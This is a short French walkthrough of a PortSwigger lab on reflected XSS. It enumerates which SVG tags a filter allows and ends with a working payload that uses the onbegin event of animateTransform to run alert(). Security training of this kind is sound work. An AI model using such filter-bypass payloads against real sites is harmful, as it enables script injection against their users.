---
icon: code
---

# XSS réfléchi — balises SVG autorisées

### Reflected XSS with some SVG markup allowed

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-some-svg-markup-allowed" %}

Vulnérabilité XSS réfléchi simple. L’application bloque les balises HTML courantes mais laisse passer certaines balises SVG et certains attributs/événements. Objectif : déclencher `alert()` via une balise SVG.

<figure><img src="../../.gitbook/assets/{F281A669-97E0-42B4-A6FA-2DF3DC9B8AD8}.png" alt=""><figcaption></figcaption></figure>

* Les balises HTML classiques sont bloquées.
* On effectue un bruteforce/recensement des balises autorisées.

{% embed url="https://portswigger.net/web-security/cross-site-scripting/cheat-sheet" %}

<figure><img src="../../.gitbook/assets/{7DF6EEFF-F047-4412-84A4-168EB1FA742D}.png" alt=""><figcaption></figcaption></figure>

* Réponse du serveur / tests montrant les balises trouvées : `animateTransform`, `image`, `svg`, `title`.

```javascript
<svg><animateTransform a=1>
<svg><animateTransform%20§a§=1>
```

* Tests d’insertions successives :
  * `<svg><animateTransform a=1>` — insertion basique.
  * tentative d’encodage / variation de l’espace : `<svg><animateTransform%20a=1>` — pour contourner le filtrage.
* On repère l’événement disponible `onbegin` sur `animateTransform`.

<figure><img src="../../.gitbook/assets/{C4F662EE-4950-42C5-A8AC-9DC998B1DDCC}.png" alt=""><figcaption></figcaption></figure>

```javascript
<svg><animateTransform onbegin=alert(0)></animateTransform></svg>
```

<figure><img src="../../.gitbook/assets/{90337C91-94BF-4483-842F-6F0199B16A89}.png" alt=""><figcaption></figcaption></figure>
